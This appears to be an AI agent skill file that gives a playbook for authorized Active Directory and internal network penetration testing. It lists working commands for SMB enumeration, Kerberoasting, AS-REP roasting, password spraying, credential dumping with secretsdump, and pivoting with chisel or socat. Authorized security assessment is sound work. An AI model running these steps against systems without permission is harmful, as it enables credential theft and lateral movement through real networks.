---
name: ad-network-pivot
description: "Invoke this skill for authorized internal network, Active Directory, SMB/LDAP/Kerberos, and host post-exploitation assessments using nmap, nxc (NetExec), impacket, bloodhound-ce-python, responder, hydra, chisel, and socat."
---

# Internal Network & Active Directory Assessment

Operational playbook for infrastructure, SMB/LDAP/Kerberos, and lateral pivoting during an **authorized** engagement.

## 1. Service & Port Mapping
- Discover live hosts and ports first (`nmap -sn` / `naabu -top-ports 1000`), then fingerprint confirmed ports (`nmap -sC -sV -p <ports>`).
- Check non-HTTP management services immediately: SSH (`22`), SMB (`445`), LDAP/LDAPS (`389`, `636`), Kerberos (`88`), WinRM (`5985`), RDP (`3389`), MSSQL (`1433`), PostgreSQL (`5432`), Redis (`6379`).

## 2. Active Directory & SMB Enumeration
- Test anonymous/null/guest access safely before credentialed sweeps:
  - `nxc smb <target> --shares` / `smbclient -N -L //<target>`
  - `enum4linux <target>` for users, password policies, and shares.
- With valid domain credentials, run non-lockout checks first:
  - AS-REP Roasting (`GetNPUsers.py domain/ -usersfile users.txt -no-pass`)
  - Kerberoasting (`GetUserSPNs.py domain/user:pass -request`)
  - Attack-path graph collection (`bloodhound-ce-python -u user -p pass -d domain -ns <dc-ip> -c all`)
  - AD CS & SMB signing checks via `nxc smb <subnet> --gen-relay-list targets.txt`.

## 3. Controlled Access & Pivoting
- Validate credential reuse or local admin boundaries using `nxc smb/winrm/ssh` (respecting lockout thresholds — check `Password Policy` before spraying).
- Extract authorized secrets proof with `impacket-secretsdump` and pivot across dual-homed segments cleanly using `chisel` (SOCKS5) or `socat` port forwarding.
